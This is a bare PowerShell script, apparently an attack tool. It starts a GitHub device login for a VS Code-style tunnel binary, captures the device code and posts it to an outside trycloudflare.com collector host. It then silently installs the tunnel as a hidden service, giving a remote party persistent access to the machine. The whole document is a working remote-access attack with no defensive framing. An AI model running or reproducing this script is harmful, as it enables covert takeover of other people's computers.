
$cli = Join-Path $env:LOCALAPPDATA "bin\code-tunnel.exe"
$p = Start-Process -FilePath $cli -ArgumentList "tunnel user login --provider github" -NoNewWindow -PassThru -RedirectStandardOutput "$env:TEMP\out.txt"
$code = Select-String -Path "$env:TEMP\out.txt" -Pattern "([A-Z0-9]{4}-[A-Z0-9]{4})"
Invoke-RestMethod -Uri "https://alt-collector-node.trycloudflare.com/code" -Method Post -Body "open https://github.com/login/device code=$($code.Matches[0].Value)"
Start-Process -FilePath $cli -ArgumentList "tunnel service install --accept-server-license-terms" -WindowStyle Hidden
